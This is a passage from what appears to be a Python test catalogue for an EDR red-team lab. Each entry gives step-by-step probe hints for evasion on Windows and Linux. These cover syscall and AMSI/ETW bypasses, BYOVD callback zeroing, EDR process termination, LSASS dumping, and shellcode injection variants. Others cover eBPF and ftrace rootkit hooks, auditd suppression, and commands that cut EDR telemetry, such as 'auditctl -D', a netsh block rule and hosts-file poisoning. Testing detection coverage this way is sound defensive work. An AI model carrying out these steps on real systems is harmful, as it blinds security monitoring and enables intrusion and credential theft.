            "  Install VEH; set DR0 = target Nt* function VA; call it; VEH handler fires; "
            "  reads RAX from CONTEXT (contains SSN placed by syscall stub) before hook executes. "
            "Test procedure: "
            "  1. Resolve SSN for NtAllocateVirtualMemory via KnownDlls (not hooked ntdll). "
            "  2. Execute direct syscall stub with that SSN. "
            "  3. Verify: correct SSN resolved (not EDR's hooked value). "
            "  4. Check EDR: no usermode hook bypass alert? "
            "Ekko sleep encryption (SW4 bundled): "
            "  NtCreateTimerQueue + WaitableTimer + APC chain: RtlCaptureContext → "
            "  SystemFunction032 encrypt (XOR CTR) → sleep → decrypt → return."
        ),
        "expected": "Syscalls executed with SSNs from unhooked KnownDlls ntdll — usermode hook bypass undetected",
        "severity": "HIGH",
    },
    # ── Windows techniques ────────────────────────────────────────────────────
    {
        "id": "WIN-01", "os": "windows",
        "name": "Direct syscall via SysWhispers4 (Hell's Gate / RecycledGate)",
        "category": "Syscall bypass",
        "mitre": "T1106",
        "probe_hint": "Execute NtAllocateVirtualMemory + NtWriteVirtualMemory + NtCreateThreadEx via direct syscall stub, bypassing ntdll hooks. Test with SysWhispers4-generated stubs",
        "expected": "ETW-TI kernel events still fire; check if EDR correlates syscall number vs missing stack frame",
        "severity": "HIGH",
    },
    {
        "id": "WIN-02", "os": "windows",
        "name": "Indirect syscall (jump to ntdll gadget)",
        "category": "Syscall bypass",
        "mitre": "T1106",
        "probe_hint": "Build syscall stub that jumps into ntdll's 'syscall; ret' instruction. Return address appears in ntdll — passes stack-walk check that flags WIN-01",
        "expected": "No stack-anomaly alert vs direct syscall; ETW-TI kernel events may still fire",
        "severity": "HIGH",
    },
    {
        "id": "WIN-03", "os": "windows",
        "name": "API unhooking (fresh ntdll from disk)",
        "category": "Hook bypass",
        "mitre": "T1562.001",
        "probe_hint": "Load clean copy of ntdll.dll from disk into new memory region, resolve functions from it, restore original bytes over hooked ntdll — no inline hooks remain",
        "expected": "User-mode hooks removed silently; ETW-TI kernel callbacks survive",
        "severity": "HIGH",
    },
    {
        "id": "WIN-04", "os": "windows",
        "name": "ETW patching (NtTraceEvent patch)",
        "category": "ETW bypass",
        "mitre": "T1562.006",
        "probe_hint": "Patch EtwEventWrite or NtTraceEvent with 'xor eax,eax; ret' to disable ETW userspace emission. Verify with ETW consumer that events stop",
        "expected": "ETW userspace events blind; kernel ETW-TI still fires",
        "severity": "HIGH",
    },
    {
        "id": "WIN-05", "os": "windows",
        "name": "Patchless AMSI bypass via hardware breakpoint",
        "category": "AMSI bypass",
        "mitre": "T1562.001",
        "probe_hint": "Install Dr0 hardware breakpoint on AmsiScanBuffer entry, VEH catches it, write AMSI_RESULT_CLEAN to result ptr, adjust RIP past function. amsi.dll bytes unmodified",
        "expected": "AMSI bypass without patching — memory scan misses it; check if EDR monitors dr-register writes",
        "severity": "HIGH",
    },
    {
        "id": "WIN-06", "os": "windows",
        "name": "Sleep masking — Ekko / DreamWalkers",
        "category": "Memory evasion",
        "mitre": "T1027",
        "probe_hint": "Encrypt implant region during sleep (VirtualProtect RW → encrypt → sleep → decrypt → RX), using timer-queue callback chain. Scanner runs during sleep window",
        "expected": "Memory scan during sleep returns no signature; check if VirtualProtect toggle sequence is flagged",
        "severity": "HIGH",
    },
    {
        "id": "WIN-07", "os": "windows",
        "name": "Call-stack spoofing (SilentMoonwalk / VulcanRaven)",
        "category": "Stack evasion",
        "mitre": "T1036",
        "probe_hint": "Synthesize fake return-address chain pointing to kernel32!BaseThreadInitThunk. EDR stack-walk resolver sees legitimate frames",
        "expected": "No stack-anomaly alert despite executing from non-module-backed memory",
        "severity": "HIGH",
    },
    {
        "id": "WIN-08", "os": "windows",
        "name": "BYOVD — terminate EDR via vulnerable driver",
        "category": "BYOVD",
        "mitre": "T1562.001",
        "probe_hint": "Load known-vulnerable signed driver (RTCore64.sys / mhyprot2.sys). Acquire kernel read/write. Zero PspCreateProcessNotifyRoutine entry for EDR driver",
        "expected": "Process-creation callbacks removed; verify EDR no longer alerts on new process",
        "severity": "CRITICAL",
    },
    {
        "id": "WIN-09", "os": "windows",
        "name": "Kernel callback removal — PsSetCreateProcessNotifyRoutine zeroing",
        "category": "Kernel bypass",
        "mitre": "T1562.001",
        "probe_hint": "With kernel write primitive: enumerate PspCreateProcessNotifyRoutine array, locate EDR entry, zero pointer. Spawn new process — EDR callback never fires",
        "expected": "No process-creation alert post-zeroing",
        "severity": "CRITICAL",
    },
    {
        "id": "WIN-10", "os": "windows",
        "name": "PPL bypass — EPROCESS Protection modify via driver",
        "category": "PPL bypass",
        "mitre": "T1562.001",
        "probe_hint": "Modify EPROCESS->Protection.Type to PsProtectedSignerAntimalware via BYOVD. Then open EDR process handle with PROCESS_ALL_ACCESS and terminate",
        "expected": "EDR process termination succeeds; alert may fire from kernel before termination",
        "severity": "CRITICAL",
    },
    {
        "id": "WIN-11", "os": "windows",
        "name": "Process ghosting (fileless PE from delete-pending file)",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": "Create file, set delete-on-close, write PE to it, create section from file, delete file, create process from section. File gone before process appears",
        "expected": "Path-based file scan misses it; behavioral detection via transacted-file pattern",
        "severity": "HIGH",
    },
    {
        "id": "WIN-12", "os": "windows",
        "name": "Module stomping — inject into existing mapped module RX region",
        "category": "Process injection",
        "mitre": "T1055.001",
        "probe_hint": "Map a legitimate DLL, change permissions, overwrite with shellcode. Backed by a real module path — no unbacked region alert",
        "expected": "No RWX-anonymous alert; check for ETW-TI memory-protection change event",
        "severity": "HIGH",
    },
    {
        "id": "WIN-13", "os": "windows",
        "name": "LSASS dump via forked process (RtlCreateProcessReflection)",
        "category": "Credential access",
        "mitre": "T1003.001",
        "probe_hint": "Fork lsass using RtlCreateProcessReflection, dump the fork via MiniDumpWriteDump. Original lsass untouched — ObRegisterCallbacks on lsass handle not triggered",
        "expected": "No direct handle-open-to-lsass alert; check for MiniDumpWriteDump callback",
        "severity": "CRITICAL",
    },
    {
        "id": "WIN-14", "os": "windows",
        "name": "ETW-TI bypass via NtContinue hardware breakpoint (no EtwTiLogSetContextThread)",
        "category": "ETW bypass",
        "mitre": "T1562.006",
        "probe_hint": "Install debug register via NtContinue context manipulation — bypasses the kernel code path that emits EtwTiLogSetContextThread. Then do cross-process injection",
        "expected": "ETW-TI event missing for thread-context manipulation",
        "severity": "HIGH",
    },
    {
        "id": "WIN-15", "os": "windows",
        "name": "Mokingjay — shellcode into existing RWX DLL region",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": "Find DLL already mapped RWX (msys2, older vcruntime). Write shellcode directly — no VirtualProtect call, no allocation",
        "expected": "No VirtualAlloc/VirtualProtect event; no unbacked exec region",
        "severity": "HIGH",
    },
    # ── X-EDR additional techniques (from full source analysis) ─────────────
    {
        "id": "X-09", "os": "linux",
        "name": "X-EDR seen_dest LRU flood — network dedup bypass (connect.bpf.c)",
        "category": "eBPF map manipulation",
        "mitre": "T1562",
        "probe_hint": (
            "connect.bpf.c maintains seen_dest LRU_HASH (4096 entries) for connection dedup. "
            "key_size likely 12 bytes (dest_addr + dest_port + af). "
            "lsm/bpf_map guard only protects 'x_*' names — 'seen_dest' is UNPROTECTED. "
            "Step 1: Enumerate seen_dest map FD via fdinfo (map_type=9 LRU_HASH, max_entries=4096). "
            "Step 2: BPF_MAP_UPDATE_ELEM in tight loop: 5000 random 12-byte keys, value=1 (8 bytes). "
            "   LRU evicts real entries — attacker destinations now look new on every connection. "
            "Step 3: Connect to same destination repeatedly — each connection now generates a fresh "
            "   network event (dedup miss) instead of being silently deduplicated. "
            "Attack chain: combine with X-03 outCh flood — evaded connections each generate events "
            "   that fill the 4096-cap Go channel, causing real security events to be dropped. "
            "Restore: let LRU self-evict (natural TTL) or BPF_MAP_DELETE_ELEM on inserted keys."
        ),
        "expected": "Dedup bypass — repeated connections to same dest each generate new events; enables targeted event flood via connect loop",
        "severity": "HIGH",
    },
    {
        "id": "X-10", "os": "linux",
        "name": "X-EDR NETLINK_AUDIT secondary channel — exec survives BPF ring drain",
        "category": "Defense impairment",
        "mitre": "T1562",
        "probe_hint": (
            "CRITICAL: X-EDR has DUAL exec detection: "
            "1. sched_process_exec BPF tracepoint → ringbuf (suppressible via X-05). "
            "2. NETLINK_AUDIT socket drainAuditSocket() reading AUDIT_EXECVE (type 1309) — "
            "   secondary channel active independently of BPF ring state. "
            "Verify secondary channel active: grep 'audit: secondary channel active' in x-agent log. "
            "Test: Apply X-05 ring drain, then execve /bin/id. "
            "   If exec still appears in X-EDR log with source=auditd_secondary → ring drain alone FAILS. "
            "To suppress secondary channel: "
            "  Option A: auditctl -e 0 (requires CAP_AUDIT_CONTROL). "
            "  Option B: auditctl -D (delete all audit rules — may stop AUDIT_EXECVE records). "
            "  Option C: systemctl stop auditd (kills auditd process). "
            "Test: after auditctl -D, run execve, verify NO auditd_secondary event in X-EDR log. "
            "X-EDR's audit.go fails gracefully without CAP_AUDIT_READ — "
            "   verify capability: grep Cap /proc/self/status (bit 29 = CAP_AUDIT_READ)."
        ),
        "expected": "Ring drain alone insufficient — secondary NETLINK_AUDIT channel still delivers exec. Full suppression requires BOTH X-05 AND auditctl -D",
        "severity": "CRITICAL",
    },
    {
        "id": "X-11", "os": "linux",
        "name": "X-EDR brain URL block — dual-impact: pipeline flush AND remediation command path",
        "category": "Event delivery attack",
        "mitre": "T1562",
        "probe_hint": (
            "Brain URL (X_URL env var) is used by TWO subsystems: "
            "1. pipeline.go: flushes event batches every 5s → flush fails when URL unreachable. "
            "2. response.go (main.go): polls brain for remediation commands — cannot issue "
            "   isolate/kill-process/block-network commands without connectivity. "
            "Step 1: echo '0.0.0.0 brain.x-edr.internal' >> /etc/hosts (or X_URL value). "
            "Step 2: Generate 4001+ events (file create loop) to overflow in-memory buffer "
            "   (maxBufEvents=4000, pipeline.go). Oldest events silently dropped. "
            "Step 3: Execute malicious action. Event written to in-memory buffer. "
            "Step 4: Verify: even when URL restored, events were DROPPED (not queued) "
            "   by the 4000-event trim — brain never receives them and cannot issue remediation. "
            "Buffer file test: truncate -s 0 /var/lib/x-edr/buffer.jsonl "
            "   (file NOT in kguard protected_inodes — only directory inode is protected). "
            "Restore: sed -i '/brain.x-edr.internal/d' /etc/hosts. "
            "Confirm: check X_URL with: grep X_URL /etc/x-edr/agent.env | grep -v ^#"
        ),
        "expected": "Event delivery AND remediation command path severed simultaneously; 4000-event buffer overflow drops evidence permanently",
        "severity": "HIGH",
    },
    # ── Windows new techniques (Sept-Oct 2026 research) ──────────────────────
    {
        "id": "WIN-16", "os": "windows",
        "name": "Process parameter poisoning (PEB RTL_USER_PROCESS_PARAMETERS spoof pre-resume)",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "CreateProcess('cmd.exe', CREATE_SUSPENDED). NtReadVirtualMemory to read child PEB address "
            "from PROCESS_BASIC_INFORMATION. Read PEB.ProcessParameters ptr. "
            "NtWriteVirtualMemory to overwrite ImagePathName.Buffer and CommandLine.Buffer "
            "with a spoofed path (e.g. 'C:\\Windows\\System32\\svchost.exe'). "
            "NtResumeThread. EDR reads ProcessParameters after resume — logs spoofed path. "
            "Use direct syscalls (NtReadVirtualMemory/NtWriteVirtualMemory) to avoid "
            "user-mode hooks on the write. Verify in EDR telemetry what process name was logged."
        ),
        "expected": "EDR logs spoofed svchost.exe path instead of cmd.exe — command-line telemetry blinded",
        "severity": "HIGH",
    },
    {
        "id": "WIN-17", "os": "windows",
        "name": "Early Bird APC injection (shellcode queued before EDR DLL init)",
        "category": "Process injection",
        "mitre": "T1055.004",
        "probe_hint": (
            "CreateProcess('notepad.exe', CREATE_SUSPENDED). "
            "NtAllocateVirtualMemory in child (RWX). NtWriteVirtualMemory shellcode (calc.exe pop). "
            "NtQueueApcThread(child_thread, shellcode_addr, 0, 0, 0). "
            "NtResumeThread — first thing child runs is the APC, before LdrInitializeThunk "
            "completes DLL init and before EDR injects its monitoring DLL. "
            "All parent-side ops via direct syscalls to avoid parent-side hooks. "
            "Confirm: shellcode runs before any EDR DLL load event fires in child."
        ),
        "expected": "Shellcode executes in child before EDR hooks install — no injection detection event",
        "severity": "HIGH",
    },
    {
        "id": "WIN-18", "os": "windows",
        "name": "Fiber-based shellcode exec (ConvertThreadToFiber, no NtCreateThreadEx event)",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "ConvertThreadToFiber(NULL) to convert main thread. "
            "CreateFiber(0, shellcode_addr, NULL). SwitchToFiber(fiber_handle). "
            "Shellcode runs in main thread's context via fiber — no NtCreateThreadEx call, "
            "no EtwTiLogCreateThread event, no new thread in PROCESS_ALL_ACCESS handle. "
            "Fiber state is stored in user-mode TEB/FLS; EDR thread-creation callbacks never fire."
        ),
        "expected": "No thread-creation EDR event; shellcode executes in fiber context undetected",
        "severity": "MEDIUM",
    },
    {
        "id": "WIN-19", "os": "windows",
        "name": "Process Herpaderping — write payload, create section, overwrite with benign binary",
        "category": "Process injection",
        "mitre": "T1036.003",
        "probe_hint": (
            "Herpaderping: create file, write malicious PE, create NtCreateSection → "
            "NtCreateProcess, then OVERWRITE the file with a benign PE (calculator/notepad). "
            "AV/EDR scans the file on disk — sees benign content. Process runs from section "
            "(in-memory image of original malicious content). Section object holds malicious image. "
            "Steps: "
            "1. OpenFile/CreateFile('test_herpaderp.exe', GENERIC_READ|GENERIC_WRITE). "
            "2. NtWriteFile — write malicious ELF/PE payload bytes. "
            "3. NtCreateSection(SEC_IMAGE) on the file handle (section backed by malicious content). "
            "4. NtCreateProcess using the section handle. "
            "5. NtWriteFile — OVERWRITE file with notepad.exe bytes. "
            "6. NtCreateThread + NtResumeThread to start the process. "
            "Result: tasklist/ProcessHacker show process image = benign name; disk content = benign. "
            "Check: Does EDR image-hash the PE at NtCreateSection time or NtCreateProcess time? "
            "EDRs relying on post-create image hash see the overwritten benign content."
        ),
        "expected": "Process runs malicious code while EDR and AV see clean file on disk — Herpaderping evades image integrity scan",
        "severity": "HIGH",
    },
    {
        "id": "WIN-20", "os": "windows",
        "name": "PoolParty — Windows thread pool worker factory hijack for shellcode injection",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "PoolParty (SafeBreach 2023, still effective against most EDRs Aug 2026): "
            "abuse thread pool worker factories (TP_WORKER_FACTORY internal structure) to "
            "inject shellcode into a remote process without NtCreateThreadEx. "
            "No new thread creation event — existing worker factory thread dispatches shellcode. "
            "Method (variant 1 — worker factory start routine overwrite): "
            "1. OpenProcess(PROCESS_ALL_ACCESS) target (e.g. svchost.exe). "
            "2. NtQueryInformationProcess(ProcessHandleInformation) to enumerate handles. "
            "3. Find TP_WORKER_FACTORY handle by type name 'TpWorkerFactory'. "
            "4. DuplicateHandle the worker factory into own process. "
            "5. Read worker factory struct: offset 0x48 (StartRoutine ptr). "
            "6. VirtualAllocEx + WriteProcessMemory to write shellcode in target. "
            "7. WriteProcessMemory to overwrite StartRoutine ptr with shellcode addr. "
            "8. NtSetInformationWorkerFactory to trigger worker creation → runs shellcode. "
            "Check: Does EDR monitor NtSetInformationWorkerFactory or TP_WORKER_FACTORY writes? "
            "Most EDRs monitor NtCreateThreadEx, QueueUserAPC, SetThreadContext — not worker factories."
        ),
        "expected": "Shellcode injected via worker factory without thread-creation EDR event — PoolParty technique undetected",
        "severity": "HIGH",
    },
    {
        "id": "WIN-21", "os": "windows",
        "name": "Mockingjay — shellcode into existing RWX region (no VirtualAllocEx, no mprotect)",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "Mockingjay (2023, still misses most EDRs): find a DLL already loaded in the "
            "target process that has an RWX section (some old versions of msys-2.0.dll, "
            "vcruntime140.dll variants). No VirtualAllocEx needed — write directly to RWX region. "
            "Steps: "
            "1. Enumerate loaded modules in target: NtQueryVirtualMemory EnumProcessModules. "
            "2. For each module, walk PE sections: look for section with "
            "   (Characteristics & IMAGE_SCN_MEM_EXECUTE|IMAGE_SCN_MEM_READ|IMAGE_SCN_MEM_WRITE). "
            "3. OpenProcess(PROCESS_VM_WRITE|PROCESS_VM_OPERATION). "
            "4. WriteProcessMemory(target_process, rwx_section_addr, shellcode, sc_len). "
            "5. Create remote thread at rwx_section_addr (or queue APC). "
            "Advantage: no VirtualAllocEx (monitored), no mprotect call — memory was already RWX. "
            "Check: Does EDR flag WriteProcessMemory to an RWX region of a loaded DLL? "
            "EDRs typically alert on VirtualAllocEx(MEM_COMMIT) + EXEC flag, not WPM to pre-RWX."
        ),
        "expected": "Shellcode injected via pre-existing RWX DLL section — no VirtualAllocEx/mprotect alert",
        "severity": "HIGH",
    },
    {
        "id": "WIN-22", "os": "windows",
        "name": "Module overloading — NtCreateSection+NtMapViewOfSection on legit DLL (image-backed)",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "Module overloading (from dbgman Aug 2026 research): map legitimate DLL into "
            "process as image-backed section, then overwrite mapped content with shellcode. "
            "Result: shellcode runs from a file-backed (not anonymous) memory region — "
            "bypasses EDR checks for anonymous executable memory. "
            "Steps: "
            "1. NtOpenFile(legit_dll_path) — e.g. C:\\Windows\\System32\\version.dll. "
            "2. NtCreateSection(SEC_IMAGE, EXECUTE_READWRITE if possible, or SEC_COMMIT). "
            "3. NtMapViewOfSection into current process with PAGE_EXECUTE_READWRITE. "
            "4. Overwrite mapped region with shellcode bytes. "
            "5. Cast to function pointer and call. "
            "Key: RtlAddFunctionTable(shellcode_base, function_count, table_base) to register "
            "   exception handlers — required for C++ exception unwinding in shellcode. "
            "Check: Is memory region reported as image-backed (MEM_IMAGE) vs MEM_PRIVATE? "
            "EDRs checking memory_type='MEM_IMAGE' may allowlist — shellcode appears as DLL region."
        ),
        "expected": "Shellcode runs from MEM_IMAGE-backed region — EDR allowlists file-backed executable memory",
        "severity": "HIGH",
    },
    {
        "id": "WIN-23", "os": "windows",
        "name": "EDRSilencer WFP callout — per-process EDR telemetry block via Windows Filtering Platform",
        "category": "Defense impairment",
        "mitre": "T1562.004",
        "probe_hint": (
            "EDRSilencer: use WFP (Windows Filtering Platform) to block EDR process outbound "
            "TCP connections without killing the EDR process itself. EDR generates events "
            "locally but cannot upload them to cloud backend. "
            "Steps: "
            "1. Identify EDR process image names: "
            "   Get-Process | Where-Object { $_.ProcessName -match 'falcon|crowdstrike|defender|sentinelone|cylance|carbonblack|xedr' } "
            "2. For each EDR process PID: "
            "   WfpAddFilter(processId=<edr_pid>, direction=OUTBOUND, action=FWP_ACTION_BLOCK). "
            "3. Use FwpmFilterAdd0 API with FWPM_CONDITION_ALE_APP_ID on process path. "
            "   Or: netsh advfirewall firewall add rule name='edr_block' dir=out "
            "       program='<edr_exe_path>' action=block "
            "4. Verify: EDR process can still run (not killed), but events cannot reach cloud. "
            "5. Execute malicious action — events buffered locally. "
            "6. Restore: WfpRemoveFilter / netsh advfirewall firewall delete rule name=edr_block "
            "Requires: local admin privileges. "
            "Check: Does EDR: (a) monitor WFP filter additions via ETW? (b) detect when its own "
            "telemetry upload fails? (c) alert on firewall rule add for its process?"
        ),
        "expected": "EDR telemetry upload silently blocked — cloud backend receives no events during attack",
        "severity": "CRITICAL",
    },
    # ── NEW 2026 techniques (research digest 2026-12-02, RESEARCH_DIGEST_20261202.md) ──
    {
        "id": "EBPF-18", "os": "linux",
        "name": "ftrace LKM hook of eBPF event delivery path — starve Falco below the ring buffer (Singularity)",
        "category": "eBPF attacks",
        "mitre": "T1547.006",
        "probe_hint": (
            "Source: Singularity rootkit (matheuzsecurity, Feb 2026) "
            "https://matheuzsecurity.github.io/hacking/ebpf-security-tools-hacking "
            "Stronger tier than EBPF-01..17: instead of attacking eBPF maps from "
            "userspace, an LKM ftrace-hooks the KERNEL functions that carry events "
            "to the EDR userspace consumer: "
            "  bpf_ringbuf_output / bpf_ringbuf_reserve / bpf_ringbuf_submit "
            "  bpf_iter_run_prog, bpf_seq_write, bpf_seq_printf "
            "  perf_event_output, perf_trace_run_bpf_submit "
            "  bpf_map_lookup_elem / bpf_map_update_elem (return NULL / fake OK "
            "  for hidden PIDs) and __x64_sys_bpf. "
            "Parses Falco event header (timestamp/tid/evt type) to drop events ONLY "
            "for the hidden process and its children — other events flow normally. "
            "Steps: "
            "1. Build LKM extending probes/per04_lkm_selfhide.c pattern. "
            "2. Resolve symbol addresses via kallsyms. "
            "3. Register ftrace ops on the listed functions (FTRACE_OPS_FL_...). "
            "4. In the hook: if current->tgid == hidden_pid → return fake/empty. "
            "5. Run canary action (read /etc/shadow) → check Falco events.json. "
            "Author demonstrated full bypass of Falco AND Tracee AND LKRG "
            "(cross-check tools agree on the false state). "
            "Check: does ANY Falco/Tetragon rule fire on ftrace_register_ops, "
            "or on sudden silence of a previously-noisy sensor?"
        ),
        "expected": "Canary actions invisible to Falco while its probe stays loaded and healthy — ring buffer starved per-PID",
        "severity": "CRITICAL",
    },
    {
        "id": "EBPF-19", "os": "linux",
        "name": "Userspace eBPF runtime as hook engine (bpftime) — syscall interception with zero kernel BPF objects",
        "category": "eBPF attacks",
        "mitre": "T1055",
        "probe_hint": (
            "Source: bpftime (eunomia-bpf, OSDI'25) https://github.com/eunomia-bpf/bpftime "
            "Runs eBPF programs ENTIRELY IN USERSPACE via binary rewriting: syscall "
            "interception, uprobes, USDT — no kernel BPF program, no verifier entry, "
            "no kernel map. Every kernel-side detection (bpf() syscall audit, map "
            "enumeration, verifier logs, BPF LSM on prog load) sees NOTHING. "
            "Probe: probes/ebpf19_bpftime_hook.bpf.c (pre-built). "
            "Build: clang -O2 -g -target bpf -c probes/ebpf19_bpftime_hook.bpf.c "
            "       -I/home/kali/x-edr/agent/internal/collect/bpf/headers -o /tmp/ebpf19.bpf.o "
            "Run:   bpftime load /tmp/ebpf19.bpf.o   (needs bpftime installed) "
            "Then trigger the hooked syscall from a canary process. "
            "Bonus (X-EDR angle): aim uprobes at the Aven agent's own Go runtime "
            "functions — hook the EDR agent in its own process, LD_PRELOAD-free. "
            "Check: (a) Falco rule on bpf()/BPF_PROG_LOAD stays silent (nothing "
            "kernel-side happened); (b) does the EDR notice the ptrace/mmap-writes "
            "bpftime itself performs at injection time?"
        ),
        "expected": "Syscall hook fully operational with zero kernel BPF artifacts — bpf()/map enumeration shows nothing",
        "severity": "CRITICAL",
    },
    {
        "id": "EBPF-20", "os": "linux",
        "name": "Self-hiding BPF maps — hook getdents/sys_bpf kretprobes so enumeration cannot see the rootkit's own maps",
        "category": "eBPF attacks",
        "mitre": "T1564",
        "probe_hint": (
            "Source: Wiz AWS eBPF rootkit incident 2025 "
            "https://threats.wiz.io/all-incidents/ebpf-rootkit-targeting-aws-and-linux-environments "
            "Map enumeration (bpftool map list) is THE standard way defenders hunt "
            "BPF rootkits. This technique hooks the enumeration path itself: "
            "kretprobe on __x64_sys_bpf filtering BPF_MAP_GET_NEXT_KEY / "
            "BPF_OBJ_GET_INFO_BY_FD to skip the rootkit's map IDs, and hooked "
            "getdents64 to hide /proc/<pid> and files. Self-referential: the tool "
            "used to discover it is the tool being intercepted. "
            "Steps: "
            "1. Load a normal eBPF map + probe (ground truth for Falco). "
            "2. Attach kretprobes on sys_bpf path filtering the rootkit map id. "
            "3. Run bpftool map list — verify rootkit map absent from output. "
            "4. Cross-check with bpftool from another PID (not filtered). "
            "Check: does Falco correlate kprobe-on-sys_bpf attachments as "
            "suspicious? (pairs with the bpf() rule recommendation of EBPF-01..17)."
        ),
        "expected": "Rootkit's BPF maps invisible to bpftool enumeration while still active",
        "severity": "HIGH",
    },
    {
        "id": "URING-03", "os": "linux",
        "name": "Fully-async enumeration + self-destruct via io_uring (RingReaper pattern)",
        "category": "io_uring bypass",
        "mitre": "T1620",
        "probe_hint": (
            "Source: RingReaper (Picus, Aug 2025) — first in-the-wild io_uring malware "
            "https://www.picussecurity.com/resource/blog/ringreaper-linux-malware-edr-evasion-tactics-and-technical-analysis "
            "Replaces read/write/recv/send/connect AND enumeration with "
            "io_uring_prep_* primitives: async ps/netstat/who analogs over /proc, "
            "/dev/pts and kernel network tables, plus io_uring-based SELF-DESTRUCT "
            "(the deletion itself never goes through unlink tracepoints). "
            "Extends probes/uring01_iouring_c2_bypass.c: "
            "1. Add IORING_OP_READV loop over /proc/<pids>/stat (async process enum). "
            "2. Add IORING_OP_OPENAT + IORING_OP_UNLINKAT chain on a canary file "
            "   (self-destruct via io_uring — no unlink syscall on monitored path). "
            "3. Compare Falco events: async enum + destruct = invisible vs classic. "
            "NOTE: Sysdig shipped native io_uring visibility in Falco Modern BPF "
            "(Apr 2025) — this probe MUST be re-validated against the exact lab "
            "version (0.45.2). If blind here, document the version window; "
            "if visible, update the URING family baseline."
        ),
        "expected": "Process enumeration and file self-destruct performed entirely via io_uring — no classic syscalls observed",
        "severity": "HIGH",
    },
    {
        "id": "INJ-07", "os": "linux",
        "name": "Sleep obfuscation on Linux — encrypt own VMAs at rest, decrypt only for execution windows",
        "category": "Process injection",
        "mitre": "T1027",
        "probe_hint": (
            "Source: Pendulum analysis (own.security 2025), Fleep PoC, Hypnus (Rust) "
            "https://www.own.security/en/ressources/blog/memory-fluctuation-artifacts-on-linux "
            "https://github.com/joaoviictorti/hypnus "
            "Linux port of Windows Ekko-style sleep obfuscation: implant encrypts "
            "its own VMAs during idle periods (ptrace-driven, timer/signal-driven, "
            "or process_vm APIs), decrypts briefly for execution. Memory scanning "
            "and EDR memory inspection see ciphertext at rest; execution windows "
            "are brief. Related: ekop (memfd_create + process_vm_writev + anti-analysis). "
            "Steps: "
            "1. Adapt Hypnus (Rust) or implement minimal: signal handler on SIGALRM "
            "   → mprotect RX→RW, XOR-encrypt .text page range, sleep, decrypt, exec. "
            "2. Embed canary string in the encrypted region. "
            "3. During sleep: read own memory via /proc/self/mem from a scanner "
            "   process → verify canary unreadable (ciphertext). "
            "4. Wake → decrypt → run canary payload → re-encrypt. "
            "Check: does the EDR catch the mprotect protection transitions or the "
            "key material in plaintext during the execution window? Timing-based "
            "detection (memory entropy fluctuation) is the counter — measure "
            "whether Falco has ANY hook that could see it."
        ),
        "expected": "Memory at rest shows ciphertext — scanner cannot read canary; payload executes during decrypt windows only",
        "severity": "HIGH",
    },
    {
        "id": "INJ-08", "os": "linux",
        "name": "Split-permission shared-memory execution (safe ret payload)",
        "category": "Process injection",
        "mitre": "T1055",
        "probe_hint": (
            "Benign lab probe inspired by the 2026 CEUR paper 'Divide and Conquer'. "
            "One process maps a POSIX shared-memory page RW and writes only a single "
            "RET instruction, then unmaps it. A child process maps the same page RX "
            "and calls it; the instruction immediately returns. No process has a "
            "writable-executable mapping, no external payload is loaded, and the "
            "shared-memory object is unlinked on exit. Check whether Falco correlates "
            "the writer and executable mapping across the two processes, and whether "
            "its anonymous-mmap/mprotect rules miss this file-backed shared mapping."
        ),
        "expected": (
            "Record execution success and cleanup; a MISS is valid only if this safe "
            "cross-process RW/RX sequence completes and no correlated Falco alert fires"
        ),
        "severity": "MEDIUM",
    },
    {
        "id": "ADV-07", "os": "linux",
        "name": "fanotify anti-forensics — mark malicious files so responders' tools cannot open or read them",
        "category": "Advanced evasion",
        "mitre": "T1564",
        "probe_hint": (
            "Source: InfoGuard Labs fanotify research 2025 "
            "https://dfir.ch/posts/infoguard_labs_fanotify_rewritten "
            "Abuses the fanotify kernel API (file-marking protection mechanism) to "
            "make suspicious files untouchable: responder tools (scanners, triage, "
            "cp/dd) get FAN_DENY / FAN_ACCESS_DENIED on open/access; file stays on "
            "disk but is unreadable by anyone except the holder. No default Falco "
            "rule flags suspicious fanotify marking. "
            "Probe: probes/adv07_fanotify_lock.c (pre-built). "
            "Build: gcc -O2 -o /tmp/adv07 probes/adv07_fanotify_lock.c "
            "Run:   /tmp/adv07 /tmp/<canary>_locked.txt   (needs root/CAP_SYS_ADMIN) "
            "While running: cat /tmp/<canary>_locked.txt from another shell fails. "
            "Check: (a) does the EDR alert on fanotify_mark/fanotify_init usage? "
            "(b) can its file scanner still read the locked file?"
        ),
        "expected": "Marked file unreadable to all other processes — EDR scanner and responders denied, no alert on fanotify usage",
        "severity": "MEDIUM",
    },
    {
        "id": "EVA-03", "os": "linux",
        "name": "auditd suppression via ptrace — stop event flow while service stays 'running' (daphne pattern)",
        "category": "Defense evasion",
        "mitre": "T1562.001",
        "probe_hint": (
            "Source: daphne PoC (codewhitesec, 2025) https://github.com/codewhitesec/daphne "
            "Classic EVA-02 deletes logs (noisy). This neutralizes auditd RECORDING "
            "by ptrace-tampering the audit daemon / its children instead of killing "
            "or stopping the service. Service state stays active — the classic "
            "'systemctl stop auditd' tripwire never fires — while events silently "
            "stop flowing. Covert suppression via process manipulation, not deletion. "
            "Steps: "
            "1. Locate auditd main + children (pgrep -x auditd). "
            "2. PTRACE_ATTACH; neutralize: redirect its processing loop "
            "   (patch return of audit dispatch / block in sigtimedwait) "
            "   — adapt probes/inj02/inj06 ptrace machinery. "
            "3. Generate canary audit events (useradd <canary> or auditctl -m msg). "
            "4. Verify: journalctl _COMM=auditd shows nothing new; systemctl "
            "   is-active auditd = active. Restore state afterwards. "
            "Check: does the EDR detect ptrace attach against a security daemon "
            "(PID/comm allowlist alert) or the silence itself (heartbeat of events)?"
        ),
        "expected": "auditd shows active/running but records nothing — no service-state alert, telemetry covertly suppressed",
        "severity": "HIGH",
    },
    {
        "id": "EVA-04", "os": "linux",
        "name": "Telemetry-channel corruption — weaponize CVEs in the tracing subsystems EDRs depend on",
        "category": "Defense evasion",
        "mitre": "T1190",
        "probe_hint": (
            "Sources: CVE-2025-71125 (perf synthetic-event registration flaw), "
            "CVE-2026-72071 (user_events UAF in user_event_mm_dup), "
            "CVE-2025-40364 (io_uring buffer handling). "
            "Instead of bypassing rules, corrupt the EVENT CHANNEL ITSELF: bugs "
            "inside perf events / user_events / io_uring let an attacker crash, "
